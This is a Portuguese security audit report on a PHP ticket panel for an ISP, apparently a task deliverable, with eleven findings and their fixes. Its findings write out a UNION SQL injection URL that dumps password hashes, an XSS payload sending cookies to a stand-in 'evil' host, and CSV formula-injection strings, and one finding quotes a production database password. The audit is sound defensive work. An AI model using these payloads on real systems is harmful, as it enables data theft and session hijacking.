# RELATÓRIO TÉCNICO — LEB-100-A (Painel de Chamados, NetX ISP)

## Resumo

O sistema é um painel PHP/mysqli de chamados em produção. O núcleo funcional está
correto, mas há **duas falhas de severidade crítica** que comprometem a confidencialidade
dos dados: uma **injeção de SQL** no filtro de busca (vaza o banco inteiro, incluindo os
hashes de senha) e a **ausência total da regra de visibilidade** declarada no manifesto —
qualquer usuário autenticado enxerga e exporta os chamados de todos os outros. Há ainda
**XSS refletido** na busca, **hash de senha em MD5**, **segredos de produção embutidos no
código**, e um **erro fatal de divisão por zero** que derruba a tela principal em um estado
de banco plausível.

As correções foram feitas **in-place**, preservando integralmente a superfície pública do
`manifest.md`: assinaturas das funções, rótulos de status, nomes de rota/parâmetros,
cabeçalho e ordenação do CSV, estrutura da tabela HTML (`id`, colunas, links) e a regra de
negócio de visibilidade — que passou a ser, de fato, **aplicada**. A visibilidade foi
imposta na camada web (`index.php`), onde existe o contexto de usuário (`$_SESSION`),
porque as assinaturas das funções de `lib.php` são fixas pelo contrato e **não** carregam
`uid`/`papel`.

Três achados de alta/média severidade foram **reportados mas não corrigidos** por decisão
de engenharia (MD5, segredos vazados, CSV formula injection): corrigi-los exige rotação de
segredos / migração de schema / alteração de valores exportados — mudanças que ou são de
operação, ou quebram o contrato. O detalhamento está na seção **Decisões**.

| ID | Achado | Categoria | Severidade | Confiança | Corrigido |
| --- | --- | --- | --- | --- | --- |
| F1 | SQL Injection no filtro de busca | segurança | crítica | 97 | ✅ |
| F2 | Regra de visibilidade não aplicada (BOLA/IDOR) | segurança | crítica | 90 | ✅ |
| F3 | XSS refletido no parâmetro `busca` | segurança | alta | 95 | ✅ |
| F4 | Senhas em MD5 sem salt | segurança | alta | 95 | ❌ (reportado) |
| F5 | Divisão por zero em `mediaResposta` | bug | média | 88 | ✅ |
| F6 | Segredos de produção embutidos no código | segurança | alta | 92 | ❌ (reportado) |
| F7 | CSV formula injection no export | segurança | média | 65 | ❌ (reportado) |
| F8 | Consultas por concatenação (hardening) | qualidade | baixa | 70 | ✅ |
| F9 | Fixação de sessão no login | segurança | média | 72 | ✅ |
| F10 | Corrida no arquivo temporário do export | performance | baixa | 55 | ❌ (reportado) |
| F11 | Entrada em array derruba a página (TypeError) | bug | baixa | 70 | ✅ |

---

## F1 — SQL Injection no filtro de busca  ·  `code/lib.php:82`  ·  **crítica** · confiança **97**

**Onde.** `listarChamados()` (`lib.php:80-93`) montava a cláusula por concatenação:

```php
$sql .= " WHERE titulo LIKE '%" . $busca . "%'";
```

O `$busca` chega sem qualquer tratamento de `index.php` (`$busca = $_GET['busca']` →
`listarChamados($db, $busca)`, linhas 72-73).

**Mecanismo.** O termo é interpolado dentro de uma string SQL entre aspas simples. Uma
requisição `index.php?busca=%' UNION SELECT login,senha,papel,4,5,6,7,8,9 FROM usuarios -- -`
fecha o literal e injeta um `UNION` arbitrário. Como `listarChamados` faz `SELECT *` e o
resultado é renderizado na tabela, o atacante **lê qualquer tabela do banco** — inclusive
`usuarios.senha` (os hashes MD5). Não é injeção cega: o retorno vai para a tela. Também
permite subconsultas booleanas/`SLEEP()` para exfiltração.

**Impacto.** Comprometimento total da confidencialidade: dump de credenciais e de todos os
chamados por um usuário autenticado qualquer (ou por quem obtiver uma sessão). Severidade
**crítica**.

**O que fiz.** Reescrevi a consulta com *prepared statement* e parâmetro vinculado; o termo
agora é passado como dado (`bind_param('s', $termo)`), nunca como SQL. Mantive o `LIKE
'%...%'` (substring, incluindo o comportamento de curinga já existente) e a ordenação
`criado_em DESC`, preservando a assinatura e o retorno (com `tecnico_nome`). Corrigido.

---

## F2 — Regra de visibilidade nunca aplicada (Broken Object Level Authorization) · `code/index.php:52` (e `:44`, `:72`) · **crítica** · confiança **90**

**Onde.** O manifesto (§"Regra de negócio") determina: *cliente só vê os chamados que ele
mesmo abriu; técnico vê qualquer um*. O código **nunca** consultava `papel`/`uid` para
decidir visibilidade:

- Listagem: `listarChamados($db, $busca)` (`index.php:73`) devolve **todos** os chamados.
- Detalhe: `verChamado($db, (int) $_GET['ver'])` (`index.php:53`) devolve **qualquer**
  chamado por id, sem checar dono — IDOR clássico.
- Export: `index.php?export=csv` (`index.php:44`) entregava o CSV de **todos** os chamados a
  qualquer usuário logado.

**Mecanismo.** A sessão guarda `uid`/`papel`, mas nenhuma rota os usa como filtro. Um
cliente autenticado (`ana`) abre `index.php?ver=104` (chamado do `bruno`) e lê descrição,
status e prioridade de um chamado alheio; a listagem já mostra os títulos de todos; e
`?export=csv` baixa a base inteira. A regra existe no produto apenas como intenção — a
implementação a ignora.

**Impacto.** Vazamento horizontal de dados entre clientes do ISP (dados de chamado =
informação de cliente). É a regra de negócio que o manifesto manda **preservar**: hoje ela
está quebrada no sentido permissivo. Severidade **crítica**.

**O que fiz.** Apliquei a visibilidade na **camada web** (`index.php`), que é onde há
contexto de usuário — as assinaturas de `lib.php` são fixas pelo contrato e não recebem
`uid`/`papel`:

- **Detalhe** (`index.php:71`): além de `!$c`, nego quando `papel !== 'tecnico'` e
  `usuario_id !== uid`, respondendo *"Chamado nao encontrado."* (não revela a existência).
- **Listagem** (`index.php:92-96`): para cliente, filtro a lista por `usuario_id === uid`
  antes de renderizar. Técnico continua vendo tudo. Ordenação e colunas preservadas.
- **Export** (`index.php:55-58`): restrito a técnico. `exportarCsv()` é, por contrato, uma
  exportação **global** (a mesma rotina consumida pela exportação noturna); por isso não a
  alterei — apenas impedi que um cliente a dispare pela rota web. Técnico, que já enxerga
  tudo, baixa o CSV idêntico ao de antes.

Nenhuma assinatura mudou; a regra passou a ser aplicada nos dois sentidos (não esconde de
quem tem direito, não expõe a quem não tem). Corrigido.

---

## F3 — XSS refletido no parâmetro `busca`  ·  `code/index.php:79` (e `:82`)  ·  **alta** · confiança **95**

**Onde.** O valor da busca era ecoado sem escape, dentro de um atributo HTML e no corpo:

```php
echo '<form ...><input name="busca" value="' . $busca . '" ...>';   // :79
echo '<p>Resultados para: ' . $busca . '</p>';                      // :82
```

**Mecanismo.** `index.php?busca="><script>fetch('//evil/?c='+document.cookie)</script>`
fecha o atributo `value="` e injeta script no contexto da vítima. Diferente dos demais
campos (título, descrição, técnico já passam por `htmlspecialchars`), o `busca` era colado
cru. É um XSS refletido entregável por link.

**Impacto.** Execução de JS no navegador da vítima autenticada: roubo de sessão, ações em
nome do usuário. Severidade **alta**.

**O que fiz.** Envolvi as duas saídas em `htmlspecialchars($busca, ENT_QUOTES)` —
`ENT_QUOTES` fecha também o vetor de atributo com aspas. A estrutura HTML declarada no
manifesto (tabela, colunas, links) não foi tocada. Corrigido.

---

## F4 — Senhas armazenadas em MD5 sem salt  ·  `code/lib.php:15`  ·  **alta** · confiança **95**

**Onde.** `autenticar()` (`lib.php:13-21`) faz `$hash = md5($senha)` e compara contra
`usuarios.senha` (`CHAR(32)`, `schema.sql:7`; seed em `MD5(...)`).

**Mecanismo.** MD5 é rápido e sem salt. Com o dump viabilizado por F1 (ou qualquer leak de
backup), os hashes caem a senhas em minutos por força bruta/rainbow tables. `senha123` e
`tecmaster` do seed são triviais. Não há `password_verify`, nem custo adaptativo.

**Impacto.** Após qualquer vazamento da tabela, as senhas são recuperáveis — e usuários
reusam senha entre serviços. Severidade **alta**.

**Por que NÃO corrigi (reportado).** Trocar para `password_hash`/`password_verify` quebraria
o contrato imediatamente: os hashes existentes são MD5, o schema é `CHAR(32)` e o manifesto
(§"Dados de teste") exige que `ana/senha123` etc. autentiquem. Uma migração segura é
possível mas **não é um patch pontual**: exige (1) alargar `usuarios.senha` para
`VARCHAR(255)`, (2) `autenticar` com verificação dupla (valida MD5 legado **e** re-hasheia
com `password_hash` no primeiro login bem-sucedido), (3) janela de convivência até todos
migrarem. Isso toca a camada de dados e o schema — fora do "evoluir sem quebrar" deste
passo. Deixei o plano documentado em **Decisões**; a mitigação imediata de maior impacto
(F1) já fecha o principal caminho de vazamento dos hashes.

---

## F5 — Divisão por zero derruba a listagem  ·  `code/lib.php:116`  ·  **média** · confiança **88**

**Onde.** `mediaResposta()` somava `minutos_resposta` e retornava `$soma / $qtd`
(`lib.php:116`).

**Mecanismo.** Se nenhum chamado tem `minutos_resposta` preenchido (base recém-criada, ou
período em que nada recebeu 1ª resposta), `$qtd === 0`. Em **PHP 8.4** (confirmado no
ambiente), `$soma / 0` lança `DivisionByZeroError` — **erro fatal**. Como `index.php:74`
chama `mediaResposta($db)` ao montar a listagem, a tela principal inteira passa a responder
500.

**Impacto.** Indisponibilidade do painel em um estado de dados plausível, sem envolvimento
de atacante. Severidade **média** (disponibilidade, gatilho realista).

**O que fiz.** Guardei o caso `$qtd === 0`, retornando `0.0` (compatível com o tipo de
retorno `float` e com a leitura "0 min" no topo do painel). Corrigido.

---

## F6 — Segredos de produção embutidos no código  ·  `code/config.php:12` (e `:15`)  ·  **alta** · confiança **92**

**Onde.** `config.php` traz, em texto claro, a senha do banco de produção como fallback
(`DB_PASS`, linha 12: `'N3tX@2013!prod'`) e uma chave de API SMTP (`SMTP_API_KEY`, linha 15:
`'netx-smtp-...'`) totalmente hardcoded.

**Mecanismo.** Qualquer pessoa com acesso de leitura ao repositório/arquivo (dev, backup,
LFI, deploy exposto) obtém credenciais válidas de produção. A chave SMTP nem sequer tem
origem em `getenv`.

**Impacto.** Acesso direto ao banco e à central de e-mail transacional (envio de e-mail em
nome do ISP, phishing). Severidade **alta**.

**Por que NÃO corrigi (reportado).** Um segredo que já esteve no código-fonte está
**comprometido** — editar o arquivo não o remedia; a ação necessária é **rotacionar** as
credenciais e injetá-las por ambiente/secret manager (operação, fora do código). Além
disso, remover o fallback `DB_PASS` de um sistema "em produção desde 2013" pode derrubar o
deploy que depende exatamente desse valor-padrão — exatamente o tipo de "melhoria que
quebra" que o escopo pede para evitar. Recomendação em **Decisões**: rotacionar ambos,
passar a exigir as variáveis de ambiente (o `DB_PASS` já aceita `getenv`) e remover os
literais só após o deploy estar provendo os segredos.

---

## F7 — CSV formula injection no export  ·  `code/lib.php:138`  ·  **média** · confiança **65**

**Onde.** `exportarCsv()` escreve `titulo` (controlado pelo usuário que abre o chamado)
direto na célula do CSV (`lib.php:138-144`), via `fputcsv`.

**Mecanismo.** `fputcsv` cuida de aspas/escape de CSV, mas **não** neutraliza fórmulas. Um
título como `=HYPERLINK("//evil","clique")` ou `=cmd|'/c calc'!A1` vira fórmula ativa quando
o CSV é aberto no Excel/LibreOffice/Sheets por um operador. É um vetor de ataque sobre quem
consome o export (back-office), não sobre o servidor.

**Impacto.** Execução de fórmula/ex-filtração no cliente de planilha de um funcionário.
Severidade **média**; confiança moderada porque depende do software de planilha do
consumidor.

**Por que NÃO corrigi (reportado).** A mitigação usual (prefixar `'` ou `\t` em células que
começam com `= + - @`) **altera o valor exportado**. O manifesto define o CSV como contrato
consumido pela integração de faturamento e pelo relatório gerencial, que fazem *parsing* dos
valores — prefixar corromperia esses consumidores. A neutralização correta pertence ao
momento da importação em planilha, não ao contrato de dados. Reportado com o trade-off
explícito.

---

## F8 — Consultas montadas por concatenação (hardening)  ·  `code/lib.php:69` (e `:100`)  ·  **baixa** · confiança **70**

**Onde.** `tecnicoNome()` (`lib.php:69`) e `verChamado()` (`lib.php:100`) concatenavam o id
na SQL (`... WHERE id = ' . $id`).

**Mecanismo.** Hoje **não** são exploráveis: ambos os ids chegam já forçados a inteiro
(parâmetros `?int`/`int`; `index.php` faz `(int) $_GET['ver']`). O problema é de
fragilidade/defesa-em-profundidade: a segurança depende de um `cast` distante no chamador;
qualquer novo chamador que passe um valor não-inteiro reabriria injeção, e o padrão
"concatenar na SQL" é o mesmo que causou F1.

**Impacto.** Sem impacto atual; risco latente de regressão para injeção. Severidade
**baixa**.

**O que fiz.** Converti as duas para *prepared statements* (`bind_param('i', ...)`),
uniformizando o acesso a dados em parâmetros vinculados. Comportamento e assinaturas
idênticos. Corrigido.

---

## F9 — Fixação de sessão no login  ·  `code/index.php:24`  ·  **média** · confiança **72**

**Onde.** No login bem-sucedido (`index.php:23-28`, original), o código gravava
`$_SESSION['uid']` **sem** renovar o id de sessão.

**Mecanismo.** Um atacante que fixe/conheça o `PHPSESSID` da vítima antes do login (link com
id fixo, subdomínio, etc.) continua com uma sessão válida depois que a vítima autentica,
pois o identificador não muda na elevação de privilégio.

**Impacto.** Sequestro de sessão autenticada. Severidade **média**.

**O que fiz.** Adicionei `session_regenerate_id(true)` imediatamente após a autenticação
bem-sucedida, antes de gravar os dados na sessão. Mudança local e sem efeito no contrato.
Corrigido.

---

## F10 — Corrida no arquivo temporário do export  ·  `code/lib.php:125`  ·  **baixa** · confiança **55**

**Onde.** `exportarCsv()` grava sempre no caminho fixo `EXPORT_DIR . '/chamados.csv'`
(`lib.php:125-126`) e depois faz `readfile`.

**Mecanismo.** Dois exports concorrentes abrem o mesmo arquivo em modo `w`; as escritas se
intercalam e um `readfile` pode pegar conteúdo parcial/misturado. Como o conteúdo é global
(os mesmos dados para todos), não há vazamento cruzado, mas pode gerar CSV corrompido sob
concorrência. Há também I/O de disco desnecessário a cada download.

**Impacto.** CSV eventualmente truncado/corrompido sob concorrência. Severidade **baixa**.

**Por que NÃO corrigi (reportado).** O caminho fixo pode ser um efeito colateral do qual
outra rotina do ISP dependa (ler `tmp/chamados.csv` após a exportação noturna). Trocar para
arquivo único por requisição (`tempnam`) ou streaming por `php://output` removeria esse
artefato de caminho conhecido — um risco de compatibilidade desproporcional à severidade
baixa. Reportado; recomendação de correção (temp único + `rename` atômico, ou streaming
direto) em **Decisões**.

---

## F11 — Entrada em array derruba a página (TypeError)  ·  `code/index.php:72` (e `:22`)  ·  **baixa** · confiança **70**

**Onde.** `$busca = $_GET['busca']` (`index.php:72`) e
`autenticar($db, $_POST['login'], ...)` (`index.php:22`) passavam a entrada direto para
parâmetros tipados `string`.

**Mecanismo.** `index.php?busca[]=x` faz `$_GET['busca']` ser um **array**; passá-lo a
`listarChamados(string $busca)` lança `TypeError` em PHP 8 → erro fatal na listagem. O mesmo
vale para `login[]`/`senha[]` no POST de login.

**Impacto.** Negação de serviço trivial por URL malformada; sem atacante sofisticado.
Severidade **baixa**.

**O que fiz.** Normalizei as entradas para string antes de usá-las (`is_string(...) ? ... :
''`) na busca (`index.php:88-89`) e no login (`index.php:24-25`). Corrigido.

---

## Decisões — o que deliberadamente **não** mudei

1. **Assinaturas de `lib.php` (contrato).** Nenhuma função ganhou/perdeu parâmetro. A regra
   de visibilidade (F2) exigiria idealmente `uid`/`papel` nas funções, mas isso quebraria o
   manifesto e os consumidores externos (exportação noturna, relatório gerencial). Apliquei
   a visibilidade na camada web (`index.php`), que já tem o contexto de usuário. **Preço
   aceito:** a filtragem do cliente ocorre após o `SELECT` (sobre poucas linhas, custo
   irrelevante neste painel), em troca de manter o contrato intacto.

2. **MD5 das senhas (F4).** Mantido. Migração segura exige alargar `usuarios.senha` para
   `VARCHAR(255)` e re-hash transparente no login (`password_hash` + verificação dupla),
   tocando schema e camada de dados. É a evolução recomendada, mas não cabe num passo que
   não pode quebrar o login dos usuários/seed existentes.

3. **Segredos em `config.php` (F6).** Não editei o arquivo. Segredo que já esteve em código
   está comprometido: a correção é **rotacionar** `DB_PASS` e `SMTP_API_KEY` e provê-los por
   ambiente/secret manager; e remover o fallback de `DB_PASS` só depois que o deploy estiver
   injetando o valor — removê-lo agora arrisca derrubar a produção legada.

4. **CSV formula injection (F7).** Não neutralizei as células. Prefixar `= + - @` mudaria os
   valores exportados, que o faturamento e o relatório gerencial fazem *parse* — quebra de
   contrato. A defesa pertence à importação em planilha.

5. **Arquivo temporário do export (F10).** Mantido o caminho fixo por possível dependência
   externa (leitura de `tmp/chamados.csv`). Recomendo, quando houver janela, temp único por
   requisição com `rename` atômico ou streaming por `php://output`.

6. **Média de resposta global para clientes.** `mediaResposta()` é um KPI agregado do painel
   (sem `uid` na assinatura) e continua global, inclusive para clientes. É uma estatística
   agregada, não um chamado individual; não viola a regra de visibilidade (que trata de
   *chamados*, não de indicadores). Mantido por contrato.

7. **Link "Exportar CSV" visível para cliente.** O link permanece na listagem para todos
   (estrutura HTML mínima), mas a rota agora redireciona o cliente de volta à listagem
   (F2). Não escondi o link para não alterar o HTML além do necessário; o clique é inócuo.

8. **`exportarCsv` / `formatarStatus` / `rotuloPrioridade` — comportamento.** Preservados ao
   pé da letra (cabeçalho exato `ID,Titulo,Status,Tecnico,Aberto em`, ordenação por `id`,
   rótulos `Aberto`/`Em atendimento`/`Resolvido`, rótulos de prioridade). A aninhamento
   profundo de `if` em `rotuloPrioridade` é dívida de legibilidade, mas mexer nele é risco
   sem ganho de correção — deixado como está.
